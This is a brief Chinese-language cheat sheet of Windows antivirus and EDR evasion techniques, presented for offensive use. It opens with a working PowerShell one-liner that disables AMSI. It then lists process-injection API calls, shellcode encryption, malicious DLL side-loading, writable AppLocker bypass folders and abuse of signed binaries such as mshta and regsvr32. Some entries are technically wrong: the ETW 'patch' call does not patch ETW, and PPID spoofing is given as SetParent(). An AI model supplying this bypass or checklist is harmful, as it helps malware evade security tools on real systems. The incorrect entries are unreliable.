# 免杀与规避

## 1. AMSI绕过

```powershell
[Ref].Assembly.GetType("System.Management.Automation.AmsiUtils").GetField("amsiInitFailed","NonPublic,Static").SetValue($null,$true)
```

## 2. ETW Patch

```csharp
NtSetInformationProcess(-1,ProcessTlsInformation,0,0)
```

## 3. DLL Unhooking

```text
手动映射DLL
```

## 4. 进程注入

```csharp
VirtualAlloc()
WriteProcessMemory()
CreateRemoteThread()
```

## 5. Shellcode加密

```text
XOR加密
AES加密
```

## 6. 进程伪装

```text
修改进程名
盗用合法进程
```

## 7. PPID欺骗

```text
SetParent()
```

## 8. DLL侧加载

```text
白名单程序 + 恶意DLL
```

## 9. AppLocker绕过

```text
受限目录
- C:\Windows\Tasks
- C:\Windows\Temp
- %USERPROFILE%
```

## 10. 签名二进制利用

```text
使用已签名二进制
rundll32.exe
regsvr32.exe
mshta.exe
```

## 11. CLR注入

```text
PowerShell加载C#
```
